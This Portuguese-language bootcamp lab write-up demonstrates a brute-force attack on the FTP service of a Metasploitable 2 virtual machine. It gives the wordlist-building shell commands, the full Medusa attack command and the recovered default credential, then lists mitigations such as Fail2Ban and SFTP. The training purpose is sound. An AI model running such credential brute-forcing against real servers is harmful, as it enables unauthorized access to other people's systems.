
Ataque de Brute Force em FTP com Medusa

Projeto prático do bootcamp da DIO demonstrando um ataque de força bruta contra o serviço FTP do Metasploitable 2 e suas medidas de mitigação.

Ambiente
Atacante:Kali Linux (VirtualBox)
Alvo:Metasploitable 2 (192.168.56.101)
Ferramenta: Medusa

 🚀 Execução do Ataque

Criação das wordlists:
bash
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6

Resultado:

Credencial encontrada: msfadmin / msfadmin

Validação: Acesso confirmado via terminal com ftp 192.168.56.101 (230 Login successful).

🛡️ Como Evitar (Mitigação)
Senhas fortes: Não usar senhas padrão ou óbvias.

Atualizações: Manter o sistema e os serviços sempre atualizados para corrigir falhas.

Testes periódicos: Auditar o ambiente regularmente para identificar brechas.

Bloqueio de tentativas: Limitar falhas de login (ex: Fail2Ban) e usar SFTP em vez de FTP.
